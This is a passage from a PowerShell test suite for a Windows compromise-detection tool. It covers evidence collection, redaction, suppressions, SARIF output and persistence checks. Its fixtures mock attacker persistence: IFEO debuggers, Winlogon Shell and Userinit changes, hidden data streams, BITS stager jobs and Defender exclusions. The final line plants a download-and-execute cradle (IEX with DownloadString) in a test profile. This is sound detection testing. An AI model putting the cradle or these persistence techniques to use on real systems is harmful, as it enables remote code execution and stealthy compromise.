        Microsoft.PowerShell.Management\Get-Content -LiteralPath $LiteralPath
    }
    $fe = Get-FileEvidence -Path $evFile
    Assert-True ($fe.Sha256 -eq $expectedHash -and $fe.Size -eq $expectedSize) "Get-FileEvidence returns the real SHA-256 and size" "hash=$($fe.Sha256) size=$($fe.Size)"
    Assert-True ($fe.DownloadedFrom -eq "https://example.test/report.pdf") "Get-FileEvidence reads HostUrl from the Zone.Identifier stream" "got: $($fe.DownloadedFrom)"
    Assert-True ($fe.Modified -match '^\d{4}-\d{2}-\d{2}T' -and $fe.Created -match '^\d{4}-\d{2}-\d{2}T') "File evidence dates are ISO 8601"
    Remove-Item Function:\Get-Content
    $feMissing = Get-FileEvidence -Path (Join-Path $testTempDir "no_such_file.bin")
    Assert-True ($feMissing.Error -eq "File not found") "Get-FileEvidence on a missing file reports an error instead of throwing"
    Remove-Item -LiteralPath $evFile -Force -ErrorAction SilentlyContinue

    $savedEv = @{ Findings = $script:Findings; Targets = $script:FindingTargets; Cache = $script:EvidenceCache; CheckErrors = $script:CheckErrors; Mode = $script:RedactMode; Map = $script:RedactMap; Config = $script:Config }
    try {
        $script:Config = Get-DefaultConfig
        function New-EvFinding { param([string]$Id, [string]$Path)
            $f = [PSCustomObject]@{ FindingId = $Id; RuleId = "AIH-FS-TEMP-FILE"; Severity = "WARNING" }
            $script:FindingTargets[$Id] = @{ Path = $Path }
            return $f
        }
        # Redaction, including the 8.3 profile form
        $script:RedactMode = $true
        $script:RedactMap = [ordered]@{ "C:\Users\alice" = "C:\Users\REDACTED-USER"; "C:\Users\ALICE~1" = "C:\Users\REDACTED-USER"; "alice" = "REDACTED-USER"; "ALICE~1" = "REDACTED-USER"; "DESKTOP-X" = "REDACTED-PC" }
        $script:EvidenceCache = @{}; $script:FindingTargets = @{}
        function Get-FileEvidence { param([string]$Path) [ordered]@{ Path = $Path; Owner = "DESKTOP-X\alice"; Sha256 = "AB" } }
        $f1 = New-EvFinding -Id "ev000001" -Path "C:\Users\ALICE~1\x.exe"
        Invoke-EvidencePass -Findings @($f1) -TimeoutSeconds 30
        $evJson = $f1.Evidence | ConvertTo-Json -Depth 6
        Assert-True ($f1.Evidence -and $evJson -notmatch 'alice' -and $evJson -notmatch 'ALICE~1' -and $evJson -notmatch 'DESKTOP-X') "Stored evidence is redacted, 8.3 profile path included" $evJson
        $script:RedactMode = $false

        # An evidence function that throws becomes Evidence.Error, not a check error
        $script:EvidenceCache = @{}; $script:FindingTargets = @{}
        $script:CheckErrors = [System.Collections.ArrayList]::new()
        function Get-FileEvidence { param([string]$Path) throw "mock failure for evidence" }
        $f2 = New-EvFinding -Id "ev000002" -Path "C:\Temp\boom.exe"
        Invoke-EvidencePass -Findings @($f2) -TimeoutSeconds 30
        Assert-True ($f2.Evidence.Error -match "mock failure" -and $script:CheckErrors.Count -eq 0) "A throwing evidence function gives Evidence.Error and no check error" "errors=$($script:CheckErrors.Count)"

        # Time budget: 3000 distinct paths at 10 ms each, 2 s budget
        $script:EvidenceCache = @{}; $script:FindingTargets = @{}
        function Get-FileEvidence { param([string]$Path) Start-Sleep -Milliseconds 10; [ordered]@{ Path = $Path } }
        $many = @(1..3000 | ForEach-Object { New-EvFinding -Id ("evm{0:D5}" -f $_) -Path "C:\Temp\f$_.exe" })
        $clock = [System.Diagnostics.Stopwatch]::StartNew()
        Invoke-EvidencePass -Findings $many -TimeoutSeconds 2
        $clock.Stop()
        $skipped = @($many | Where-Object { $_.Evidence.Skipped -eq "time budget" }).Count
        $done = @($many | Where-Object { $_.Evidence.Path }).Count
        Assert-True ($clock.Elapsed.TotalSeconds -lt 5 -and $skipped -ge 1 -and $done -ge 1) "The evidence pass stops at its time budget and marks the rest skipped" "elapsed=$([int]$clock.Elapsed.TotalSeconds)s skipped=$skipped done=$done"

        # One shared path: one call
        $script:EvidenceCache = @{}; $script:FindingTargets = @{}; $script:EvCalls = 0
        function Get-FileEvidence { param([string]$Path) $script:EvCalls++; [ordered]@{ Path = $Path } }
        $shared = @(1..3000 | ForEach-Object { New-EvFinding -Id ("evs{0:D5}" -f $_) -Path "C:\Temp\same.exe" })
        Invoke-EvidencePass -Findings $shared -TimeoutSeconds 30
        Assert-True ($script:EvCalls -eq 1 -and @($shared | Where-Object { $_.Evidence.Path }).Count -eq 3000) "3,000 findings for one path collect its evidence once" "calls=$($script:EvCalls)"

        # Process evidence must belong to the process the finding was about (PID reuse)
        $script:Config = Get-DefaultConfig
        function Get-CimInstance { param($ClassName, $Filter, $OperationTimeoutSec, $ErrorAction)
            [PSCustomObject]@{ ProcessId = 4242; ParentProcessId = 0; Name = "notes.exe"; ExecutablePath = "C:\Apps\Notes\notes.exe"; CommandLine = "notes.exe"; CreationDate = [datetime]"2026-01-02T03:04:05Z" }
        }
        function Invoke-CimMethod { param($InputObject, $MethodName, $ErrorAction) [PSCustomObject]@{ User = "analyst"; Domain = "DESKTOP-X" } }
        function Get-FileEvidence { param([string]$Path) [ordered]@{ Path = $Path } }
        $script:EvidenceCache = @{}; $script:FindingTargets = @{}
        $pm = Get-ProcessEvidence -ProcessId 4242 -ExpectedPath "C:\Other\other.exe"
        Assert-True ($pm.Error -eq "Process no longer running (PID reused)" -and -not $pm.Contains('Name')) "Process evidence for a reused PID (different path) is an error, not another process's data" "got: $($pm | ConvertTo-Json -Compress)"
        $pk = Get-ProcessEvidence -ProcessId 4242 -ExpectedPath "c:\apps\notes\NOTES.exe"
        Assert-True ($pk.Name -eq "notes.exe" -and $pk.File.Path -eq "C:\Apps\Notes\notes.exe" -and -not $pk.Contains('Error')) "Process evidence with a matching path (case-insensitive) is collected"
        $pf = [PSCustomObject]@{ FindingId = "ev000010"; RuleId = "AIH-PROC-ATTACK-TOOL"; Severity = "CRITICAL" }
        $script:FindingTargets["ev000010"] = @{ ProcessId = 4242; Path = "C:\Other\other.exe" }
        Invoke-EvidencePass -Findings @($pf) -TimeoutSeconds 30
        Assert-True ($pf.Evidence.Error -match "PID reused") "The evidence pass passes the finding's path, so a reused PID is reported"
        function Get-CimInstance { param($ClassName, $Filter, $OperationTimeoutSec, $ErrorAction) $null }
        $pg = Get-ProcessEvidence -ProcessId 4242 -ExpectedPath "C:\Apps\Notes\notes.exe"
        Assert-True ($pg.Error -eq "Process no longer running") "Process evidence for a PID that no longer exists is an error"

        # INFO findings and rules without an evidence kind get none
        $script:FindingTargets = @{}
        $info = New-EvFinding -Id "ev000003" -Path "C:\Temp\i.exe"; $info.Severity = "INFO"
        $noKind = New-EvFinding -Id "ev000004" -Path "C:\Temp\n.exe"; $noKind.RuleId = "AIH-GEN-NOT-ADMIN"
        Invoke-EvidencePass -Findings @($info, $noKind) -TimeoutSeconds 30
        Assert-True (-not $info.PSObject.Properties['Evidence'] -and -not $noKind.PSObject.Properties['Evidence']) "INFO findings and rules without an evidence kind get no Evidence"
    } finally {
        $script:Findings = $savedEv.Findings; $script:FindingTargets = $savedEv.Targets; $script:EvidenceCache = $savedEv.Cache
        $script:CheckErrors = $savedEv.CheckErrors; $script:RedactMode = $savedEv.Mode; $script:RedactMap = $savedEv.Map
        $script:Config = $savedEv.Config
    }
    Assert-True ((Get-DefaultConfig).EvidenceTimeoutSeconds -eq 30) "EvidenceTimeoutSeconds defaults to 30"
    Assert-True ((Get-Content "$repoRoot\config\config.example.json" -Raw | ConvertFrom-Json).EvidenceTimeoutSeconds -eq 30) "config.example.json lists EvidenceTimeoutSeconds"

    Assert-True ((Get-FallbackRuleId -Category "My Module" -Title "Odd Thing: x (3)") -eq "CUSTOM-MYMODULE-ODD-THING" -and (Get-FallbackRuleId -Category "X" -Title "!!!") -eq "CUSTOM-X-FINDING") "Findings without -RuleId get a CUSTOM-<CATEGORY>-<TITLE> ID"

    $sups = @(
        [PSCustomObject]@{ rule = "AIH-NET-UNUSUAL-LISTENER"; key = "6463|*"; reason = "a" },
        [PSCustomObject]@{ rule = "AIH-PROC-UNQUOTED-*"; reason = "b" },
        [PSCustomObject]@{ key = "anything"; reason = "key alone does nothing" },
        @{ pattern = "Autorun Entry: OneDrive*"; rule = "AIH-FS-AUTORUN" },
        [PSCustomObject]@{ rule = "AIH-FS-TEMP-FILE"; key = "C:\x\[1].exe" }
    )
    $supCases = @(
        @("Unusual Listening Port: 6463 (Discord)", "AIH-NET-UNUSUAL-LISTENER", "6463|Discord", $true),
        @("Unusual Listening Port: 6464 (Discord)", "AIH-NET-UNUSUAL-LISTENER", "6464|Discord", $false),
        @("Unquoted Service Path: Foo", "AIH-PROC-UNQUOTED-SERVICE-PATH", "Foo", $true),
        @("Something", "AIH-NET-SYSTEM-PROXY", "anything", $false),
        @("Autorun Entry: OneDriveSetup", "AIH-FS-AUTORUN", "HKCU:\Run\OneDriveSetup", $true),
        @("Autorun Entry: OneDriveSetup", "AIH-FS-AUTORUN-SUSPICIOUS", "HKCU:\Run\OneDriveSetup", $false),
        @("Suspicious File in Temp: [1].exe", "AIH-FS-TEMP-FILE", "C:\x\[1].exe", $true)
    )
    $supWrong = @($supCases | Where-Object { (Test-FindingSuppressed -Title $_[0] -RuleId $_[1] -Key $_[2] -Suppressions $sups) -ne $_[3] } | ForEach-Object { "$($_[1]) $($_[2])" })
    Assert-True ($supWrong.Count -eq 0) "Suppressions match by rule, rule + key, and title pattern + rule; key alone suppresses nothing" ($supWrong -join "; ")

    $script:Config = @{ Suppressions = @([PSCustomObject]@{ rule = "AIH-FS-TEMP-FILE"; key = "C:\Users\Jane.Doe\*" }) }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:SuppressedCount = 0
    $script:RedactMode = $true
    $script:RedactMap = [ordered]@{ "C:\Users\Jane.Doe" = "C:\Users\REDACTED-USER" }
    Add-Finding -Severity "WARNING" -Category "FileSystem" -RuleId "AIH-FS-TEMP-FILE" -Key "C:\Users\Jane.Doe\AppData\Local\Temp\a.exe" -Title "Suspicious File in Temp: a.exe" -Description "d" *> $null
    $script:RedactMode = $false
    $script:RedactMap = @{}
    Assert-True ($script:Findings.Count -eq 0 -and $script:SuppressedCount -eq 1) "A suppression written against the real path still applies under -Redact"
    $script:SuppressedCount = 0

    $script:SuppressedFindings = [System.Collections.ArrayList]::new()
    $script:Config = @{ Suppressions = @([PSCustomObject]@{ rule = "AIH-PROC-*"; reason = "lab <machine>" }) }
    Add-Finding -Severity "CRITICAL" -Category "Process" -RuleId "AIH-PROC-UNSIGNED" -Key "C:\x\a.exe" -Title "Unsigned Process: a.exe" -Description "d" *> $null
    $sf = @($script:SuppressedFindings)
    Assert-True ($sf.Count -eq 1 -and $sf[0].RuleId -eq "AIH-PROC-UNSIGNED" -and $sf[0].Severity -eq "CRITICAL" -and $sf[0].Matched -eq "rule=AIH-PROC-*" -and $sf[0].Reason -eq "lab <machine>") "Suppressed findings are kept with the matching entry and its reason"
    $supReport = Join-Path $testTempDir "unit_suppressed.html"
    Generate-HtmlReport -Findings ([System.Collections.ArrayList]::new()) -SystemInfo @{ ComputerName = "U"; UserName = "u"; Domain = "u"; OSVersion = "u"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $supReport -Duration ([timespan]::FromSeconds(1)) -Version "test" -SuppressedFindings $sf | Out-Null
    $supHtml = Get-Content $supReport -Raw
    Assert-True ($supHtml -match "Suppressed \(1\)" -and $supHtml -match "including 1 CRITICAL" -and $supHtml -match "lab &lt;machine&gt;") "The report lists suppressed findings (escaped) and the verdict mentions suppressed CRITICALs"
    $catchAll = @(Test-Config -Config ([PSCustomObject]@{ Suppressions = @([PSCustomObject]@{ rule = "*" }) }) -Defaults ([PSCustomObject]@{ Suppressions = @() }))
    Assert-True (($catchAll -join " ") -match "matches every finding") "A catch-all suppression is reported" ($catchAll -join " | ")
    $script:SuppressedFindings = [System.Collections.ArrayList]::new()
    $script:SuppressedCount = 0

    $script:Config = @{ Suppressions = @() }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:RedactMode = $true
    $script:RedactMap = [ordered]@{ "C:\Users\Jane.Doe" = "C:\Users\REDACTED-USER" }
    Add-Finding -Severity "WARNING" -Category "FileSystem" -RuleId "AIH-FS-TEMP-FILE" -Key "C:\Users\Jane.Doe\AppData\Local\Temp\a.exe" -Title "Suspicious File in Temp: a.exe" -Description "d" -Details @{ Path = "C:\Users\Jane.Doe\AppData\Local\Temp\a.exe" } -MITRE @("T1204.002") *> $null
    Add-Finding -Severity "INFO" -Category "Custom" -Title "Odd Thing: 1" -Description "d" *> $null
    $script:RedactMode = $false
    $script:RedactMap = @{}
    $f0 = $script:Findings[0]
    Assert-True ($f0.RuleId -eq "AIH-FS-TEMP-FILE" -and $f0.Key -eq "C:\Users\REDACTED-USER\AppData\Local\Temp\a.exe" -and $script:Findings[1].RuleId -eq "CUSTOM-CUSTOM-ODD-THING") "Add-Finding stores RuleId and a redacted Key"

    $sarif = ConvertTo-SarifLog -Findings @($script:Findings) -Version "9.9.9"
    $sarifRun = $sarif.runs[0]
    $sarifOk = ($sarif.version -eq "2.1.0" -and $sarifRun.tool.driver.version -eq "9.9.9" -and @($sarifRun.tool.driver.rules).Count -eq 2 -and
                @($sarifRun.results).Count -eq 2 -and $sarifRun.results[0].ruleId -eq "AIH-FS-TEMP-FILE" -and $sarifRun.results[0].level -eq "warning" -and
                $sarifRun.results[1].level -eq "note" -and
                $sarifRun.results[0].partialFingerprints["amIHacked/v1"] -eq "AIH-FS-TEMP-FILE|C:\Users\REDACTED-USER\AppData\Local\Temp\a.exe" -and
                $sarifRun.results[0].locations[0].physicalLocation.artifactLocation.uri -eq "file:///C:/Users/REDACTED-USER/AppData/Local/Temp/a.exe" -and
                -not $sarifRun.results[1].Contains("locations"))
    Assert-True $sarifOk "SARIF log has rules, levels, fingerprints and file locations" ($sarif | ConvertTo-Json -Depth 12 -Compress)
    Assert-True ($sarifRun.results[0].properties.findingId -eq $f0.FindingId -and $f0.FindingId -match '^[0-9a-f]{8}([0-9a-f]{4})?$') "SARIF results carry properties.findingId" "id: $($sarifRun.results[0].properties.findingId)"
    $sarifEv = ConvertTo-SarifLog -Findings @([PSCustomObject]@{ RuleId = "AIH-FS-TEMP-FILE"; FindingId = "0123abcd"; Severity = "WARNING"; Category = "FileSystem"; Key = "k"; Title = "t"; Description = "d"; Evidence = [PSCustomObject]@{ Kind = "file"; Sha256 = ("A" * 64) } }) -Version "9.9.9"
    Assert-True ($sarifEv.runs[0].results[0].properties.evidence.Sha256 -eq ("A" * 64) -and -not $sarifRun.results[0].properties.Contains("evidence")) "SARIF properties.evidence appears only when the finding has Evidence"
    $script:Findings = $null
    $script:Config = Get-DefaultConfig

    Write-TestHeader "Severity Escalation"
    Assert-True ((Get-MaxSeverity "CRITICAL" "WARNING") -eq "CRITICAL" -and (Get-MaxSeverity "INFO" "WARNING") -eq "WARNING" -and (Get-MaxSeverity "WARNING" "CRITICAL") -eq "CRITICAL") "Get-MaxSeverity only ever raises severity"

    Write-TestHeader "Defender Exclusion Placeholder"
    $filtered = @(Select-MpExclusion @("N/A: Must be an administrator to view exclusions", "C:\Tools"))
    Assert-True ($filtered.Count -eq 1 -and $filtered[0] -eq "C:\Tools") "Non-admin 'N/A:' placeholder is dropped, real exclusions kept"

    Write-TestHeader "WMI Default Binding Allowlist"
    Assert-True (Test-IsDefaultWmiBinding '__EventFilter.Name="SCM Event Log Filter"' 'NTEventLogEventConsumer.Name="SCM Event Log Consumer"') "Default SCM Event Log binding is allowlisted"
    Assert-True (-not (Test-IsDefaultWmiBinding '__EventFilter.Name="Updater"' 'CommandLineEventConsumer.Name="Updater"')) "Non-default WMI binding is not allowlisted"
    $cimRef = [PSCustomObject]@{ Name = "SCM Event Log Filter"; CimClass = [PSCustomObject]@{ CimClassName = "__EventFilter" } }
    Assert-True ((ConvertTo-WmiRefString $cimRef) -eq '__EventFilter.Name="SCM Event Log Filter"') "CIM binding reference formats as Class.Name=""X"""
    $liveBindings = @(Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue)
    $liveDefault = @($liveBindings | Where-Object { $_.Consumer.Name -eq "SCM Event Log Consumer" })
    if ($liveDefault.Count -gt 0) {
        Assert-True (Test-IsDefaultWmiBinding (ConvertTo-WmiRefString $liveDefault[0].Filter) (ConvertTo-WmiRefString $liveDefault[0].Consumer)) "Live default SCM binding (via Get-CimInstance) is allowlisted"
    }

    Write-TestHeader "Signature Lookup Caching"
    $script:AuthenticodeCalls = 0
    function Get-AuthenticodeSignature { param($FilePath, $ErrorAction) $script:AuthenticodeCalls++; [PSCustomObject]@{ Status = "Valid" } }
    $script:SignatureCache = @{}
    $script:SignatureCheckAvailable = $true
    $null = Get-FileSignature -FilePath "C:\Windows\explorer.exe"
    $null = Get-FileSignature -FilePath "C:\WINDOWS\explorer.exe"
    Assert-True ($script:AuthenticodeCalls -eq 1) "Each file path is verified at most once per scan" "$($script:AuthenticodeCalls) calls"
    $script:SignatureCheckAvailable = $false
    $degradedSig = Get-FileSignature -FilePath "C:\Windows\notepad.exe"
    Assert-True ($degradedSig.Status -eq "CheckFailed" -and $script:AuthenticodeCalls -eq 1) "Unavailable signature checks return CheckFailed without calling the cmdlet"
    $helpersText = Get-Content "$repoRoot\lib\Helpers.ps1" -Raw
    Assert-True ($helpersText -notmatch '(?m)^\s*Import-Module\s+Microsoft\.PowerShell\.Security') "Get-FileSignature does not re-import the Security module"
    Remove-Item Function:\Get-AuthenticodeSignature
    $script:SignatureCheckAvailable = $null
    $script:SignatureCache = @{}

    Write-TestHeader "Degraded Signature Checks"
    # Simulate Get-AuthenticodeSignature being unavailable: every signature comes back as CheckFailed.
    . "$repoRoot\modules\Check-Processes.ps1"
    $script:Config = Get-DefaultConfig
    $script:Config.ProcessWhitelist = @()
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:SuppressedCount = 0
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = "CheckFailed"; StatusMessage = "mock" } }
    Invoke-ProcessesChecks *> $null
    $sigFindings = @($script:Findings | Where-Object { $_.Title -match '^(Unsigned/Invalid Process|UNSIGNED Process in Temp):' })
    Assert-True ($sigFindings.Count -eq 0) "No process finding is raised only because the signature check failed" "$($sigFindings.Count) findings, e.g. $(($sigFindings | Select-Object -First 2 -ExpandProperty Title) -join '; ')"
    Remove-Item Function:\Get-FileSignature
    . "$repoRoot\lib\Helpers.ps1"

    Write-TestHeader "Defender With Third-Party Antivirus"
    Assert-True ((Test-AVProductEnabled 0x061000) -and -not (Test-AVProductEnabled 0x060000)) "Security Center productState decoding (0x061000 on, 0x060000 off)"
    . "$repoRoot\modules\Check-DefenseEvasion.ps1"
    function Get-MpComputerStatus { [PSCustomObject]@{ AMRunningMode = "Passive Mode"; RealTimeProtectionEnabled = $false; AntivirusEnabled = $false; AntispywareEnabled = $false; AntivirusSignatureAge = 0 } }
    $script:Config = Get-DefaultConfig
    foreach ($mockAV in @(@("Contoso AV"), @())) {
        $script:MockAV = $mockAV
        function Get-ActiveThirdPartyAV { $script:MockAV }
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-DefenseEvasionChecks *> $null
        $defCrit = @($script:Findings | Where-Object { $_.Title -in @("Defender Real-Time Protection Disabled", "Antivirus Engine Disabled") })
        if ($mockAV.Count -gt 0) {
            $passive = @($script:Findings | Where-Object { $_.Title -like "*Contoso AV*" -and $_.Severity -eq "INFO" })
            Assert-True ($defCrit.Count -eq 0 -and $passive.Count -eq 1) "Third-party AV active: no Defender CRITICAL, one INFO naming the product" "$($defCrit.Count) critical, $($passive.Count) info"
        } else {
            Assert-True ($defCrit.Count -eq 2) "No other AV active: Defender-disabled CRITICALs still raised" "$($defCrit.Count) critical"
        }
    }
    Remove-Item Function:\Get-MpComputerStatus, Function:\Get-ActiveThirdPartyAV
    . "$repoRoot\lib\Helpers.ps1"
    . "$repoRoot\modules\Check-DefenseEvasion.ps1"

    Write-TestHeader "Defense Checks Without Their Data Source"
    function Get-MpComputerStatus { [CmdletBinding()] param() Write-Error "0x800106ba: the service is not running" }
    function Get-MpPreference { [CmdletBinding()] param() Write-Error "0x800106ba: the service is not running" }
    function Get-ActiveThirdPartyAV { @() }
    function Get-WinEvent { [CmdletBinding()] param([hashtable]$FilterHashtable, [string]$LogName, [string]$FilterXPath, [int]$MaxEvents) Write-Error "Attempted to perform an unauthorized operation." }
    . "$repoRoot\modules\Check-FileSystem.ps1"
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:CheckErrors = [System.Collections.ArrayList]::new()
    try {
        Invoke-DefenseEvasionChecks *> $null
        Test-DefenderExclusion *> $null
        $unreadableBaselineExclusions = Get-BaselineDefenderExclusion
    } finally {
        Remove-Item Function:\Get-MpComputerStatus, Function:\Get-MpPreference, Function:\Get-ActiveThirdPartyAV, Function:\Get-WinEvent
        . "$repoRoot\modules\Check-DefenseEvasion.ps1"
    }
    $defNoStatus = @($script:Findings | Where-Object { $_.RuleId -in @("AIH-DE-DEFENDER-UNQUERYABLE", "AIH-DE-DEFENDER-SERVICE-STOPPED") -and $_.Severity -ne "INFO" })
    Assert-True ($defNoStatus.Count -eq 1) "Defender status that cannot be read is reported (and not as INFO when no other antivirus is active)" (($script:Findings | ForEach-Object RuleId) -join ", ")
    Assert-True (@($script:CheckErrors | Where-Object { $_.Check -eq "Event log clearing" }).Count -eq 1) "An unreadable Security log is recorded as a check that could not run"
    Assert-True (@($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-DEFENDER-EXCLUSIONS-UNQUERYABLE" -and $_.Severity -eq "WARNING" }).Count -eq 1) "Defender exclusions that cannot be read are reported"
    Assert-True ($null -eq $unreadableBaselineExclusions) "A baseline does not record Defender exclusions it could not read"
    . "$repoRoot\lib\Helpers.ps1"

    Write-TestHeader "FileSystem Check Isolation"
    . "$repoRoot\modules\Check-FileSystem.ps1"
    # The checks are the module's Test-* functions without parameters (its Test-* helpers take arguments)
    $fsChecks = @(Get-Command -CommandType Function -Name "Test-*" | Where-Object { $_.ScriptBlock.File -like "*\modules\Check-FileSystem.ps1" -and $_.Parameters.Count -eq 0 } | ForEach-Object Name)
    $script:FsCalls = [System.Collections.ArrayList]::new()
    foreach ($fsCheck in $fsChecks) {
        Set-Item -Path "Function:\$fsCheck" -Value ([scriptblock]::Create("`$script:FsCalls.Add('$fsCheck') | Out-Null"))
    }
    Set-Item -Path "Function:\Test-RecentSystemBinary" -Value { $script:FsCalls.Add("Test-RecentSystemBinary") | Out-Null; throw "simulated failure" }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-FileSystemChecks *> $null
    $fsErr = @($script:Findings | Where-Object { $_.Title -eq "FileSystem Check Error: Test-RecentSystemBinary" })
    Assert-True ($fsChecks.Count -ge 13 -and $script:FsCalls.Count -eq $fsChecks.Count -and $fsErr.Count -eq 1) "An error in one FileSystem check is reported and the remaining checks still run" "$($script:FsCalls.Count) of $($fsChecks.Count) checks ran, $($fsErr.Count) error finding(s)"
    foreach ($fsCheck in $fsChecks) { Remove-Item "Function:\$fsCheck" -ErrorAction SilentlyContinue }
    . "$repoRoot\modules\Check-FileSystem.ps1"

    Write-TestHeader "BITS URL Host"
    $ipCases = @(
        @("http://203.0.113.5/payload.exe", "203.0.113.5"),
        @("https://[2001:db8::1]:8443/a", "2001:db8::1"),
        @("https://download.windowsupdate.com/x.cab", $null),
        @("http://203.0.113.5.example.com/a", $null),
        @("", $null)
    )
    $ipWrong = @($ipCases | Where-Object { (Get-UrlIpHost $_[0]) -ne $_[1] } | ForEach-Object { $_[0] })
    Assert-True ($ipWrong.Count -eq 0) "BITS raw-IP check recognises IP literal hosts in full URLs" ($ipWrong -join ", ")

    Write-TestHeader "Persistence Detections"
    # Registry-based persistence: IFEO debugger, AppInit_DLLs, Winlogon Shell and Userinit
    function Get-ChildItem {
        [CmdletBinding()] param([Parameter(Position = 0)][string]$Path, [switch]$File, [string]$Filter, [switch]$Force)
        if ($Path -like "*Image File Execution Options") {
            [PSCustomObject]@{ PSPath = "mock:ifeo\notepad.exe"; PSChildName = "notepad.exe" }
            [PSCustomObject]@{ PSPath = "mock:ifeo\calc.exe"; PSChildName = "calc.exe" }
        }
    }
    function Get-ItemProperty {
        [CmdletBinding()] param([Parameter(Position = 0)][string]$Path, [string]$Name)
        switch -Wildcard ($Path) {
            "mock:ifeo\notepad.exe" { [PSCustomObject]@{ Debugger = "C:\x\evil.exe" } }
            "*\CurrentVersion\Windows" { [PSCustomObject]@{ LoadAppInit_DLLs = 1; AppInit_DLLs = "C:\x\hook.dll" } }
            "*\Winlogon" { [PSCustomObject]@{ Shell = "explorer.exe, evil.exe"; Userinit = "$env:SystemRoot\system32\userinit.exe,C:\x\u.exe" } }
        }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Test-AdvancedPersistence *> $null } finally { Remove-Item Function:\Get-ChildItem, Function:\Get-ItemProperty }
    $persist = (@("AIH-FS-IFEO-DEBUGGER", "AIH-FS-APPINIT-DLLS", "AIH-FS-WINLOGON-SHELL", "AIH-FS-WINLOGON-USERINIT") | ForEach-Object { $r = $_; "$r=$(@($script:Findings | Where-Object { $_.RuleId -eq $r }).Count)" }) -join ","
    Assert-True ($persist -eq "AIH-FS-IFEO-DEBUGGER=1,AIH-FS-APPINIT-DLLS=1,AIH-FS-WINLOGON-SHELL=1,AIH-FS-WINLOGON-USERINIT=1" -and
                 @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-IFEO-DEBUGGER" -and $_.Key -eq "notepad.exe" }).Count -eq 1) "IFEO debugger, AppInit_DLLs, a modified Winlogon Shell and an extra Userinit entry are each reported; an IFEO key without a debugger is not" $persist

    # Startup folder and alternate data streams, with real files in a test profile
    $fakeAppData = Join-Path $testTempDir "persist appdata"
    $fakeStartup = Join-Path $fakeAppData "Microsoft\Windows\Start Menu\Programs\Startup"
    New-Item -ItemType Directory -Path $fakeStartup -Force | Out-Null
    "x" | Set-Content (Join-Path $fakeStartup "evil.lnk")
    "x" | Set-Content (Join-Path $fakeStartup "readme.txt")
    $adsDir = Join-Path $testTempDir "persist ads"
    New-Item -ItemType Directory -Path $adsDir -Force | Out-Null
    "a" | Set-Content (Join-Path $adsDir "downloaded.txt")
    Set-Content -Path (Join-Path $adsDir "downloaded.txt") -Stream "Zone.Identifier" -Value "[ZoneTransfer]`r`nZoneId=3"
    "b" | Set-Content (Join-Path $adsDir "innocent.txt")
    Set-Content -Path (Join-Path $adsDir "innocent.txt") -Stream "payload.exe" -Value "MZ"
    $savedAppData = $env:APPDATA; $savedTemp = $env:TEMP
    try {
        $env:APPDATA = $fakeAppData; $env:TEMP = $adsDir
        $script:Findings = [System.Collections.ArrayList]::new()
        Test-StartupFolder *> $null
        Test-AlternateDataStream *> $null
    } finally {
        $env:APPDATA = $savedAppData; $env:TEMP = $savedTemp
    }
    $startupHits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-STARTUP-FOLDER" -and "$($_.Key)" -like "$fakeStartup*" })
    Assert-True ($startupHits.Count -eq 1 -and $startupHits[0].Key -like "*evil.lnk") "A .lnk in the user Startup folder is reported; a .txt is not" (($startupHits | ForEach-Object Key) -join ", ")
    $adsHits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-ALTERNATE-DATA-STREAM" -and "$($_.Key)" -like "$adsDir*" })
    Assert-True ($adsHits.Count -eq 1 -and $adsHits[0].Key -like "*innocent.txt:payload.exe") "A non-standard data stream is reported; a Zone.Identifier stream is not" (($adsHits | ForEach-Object Key) -join ", ")

    # BITS jobs and Defender exclusions
    function Get-BitsTransfer {
        [CmdletBinding()] param([switch]$AllUsers)
        [PSCustomObject]@{ DisplayName = "updater"; JobId = "1"; JobState = "Transferring"; OwnerAccount = "u"; CreationTime = (Get-Date); FileList = @([PSCustomObject]@{ RemoteName = "https://download.windowsupdate.com/a.cab" }) }
        [PSCustomObject]@{ DisplayName = "stager"; JobId = "2"; JobState = "Suspended"; OwnerAccount = "u"; CreationTime = (Get-Date); FileList = @([PSCustomObject]@{ RemoteName = "http://files.example.net/p.bin" }) }
    }
    function Get-MpPreference { [PSCustomObject]@{ ExclusionPath = @("C:\"); ExclusionProcess = @("powershell.exe"); ExclusionExtension = @(".exe") } }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Test-BitsJob *> $null; Test-DefenderExclusion *> $null } finally { Remove-Item Function:\Get-BitsTransfer, Function:\Get-MpPreference }
    $bits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-BITS-JOB" })
    Assert-True ($bits.Count -eq 1 -and $bits[0].Key -eq "stager" -and $bits[0].Severity -eq "WARNING") "A suspended BITS job to an unknown host is reported; a Windows Update job is not" (($bits | ForEach-Object { "$($_.Key)=$($_.Severity)" }) -join ", ")
    $excl = (@("AIH-FS-DEFENDER-EXCLUSION-PATH", "AIH-FS-DEFENDER-EXCLUSION-PROCESS", "AIH-FS-DEFENDER-EXCLUSION-EXTENSION") | ForEach-Object { $r = $_; "$r=$(@($script:Findings | Where-Object { $_.RuleId -eq $r } | ForEach-Object Severity) -join '+')" }) -join ","
    Assert-True ($excl -eq "AIH-FS-DEFENDER-EXCLUSION-PATH=CRITICAL,AIH-FS-DEFENDER-EXCLUSION-PROCESS=WARNING,AIH-FS-DEFENDER-EXCLUSION-EXTENSION=WARNING") "Defender path (drive root CRITICAL), process and extension exclusions are reported" $excl

    Write-TestHeader "PowerShell Profile Injection"
    . "$repoRoot\modules\Check-DefenseEvasion.ps1"
    $profDir = Join-Path $testTempDir "profile test"
    New-Item -ItemType Directory -Path $profDir -Force | Out-Null
    $badProfile = Join-Path $profDir "bad_profile.ps1"; 'IEX (New-Object Net.WebClient).DownloadString("http://x/a.ps1")' | Set-Content $badProfile
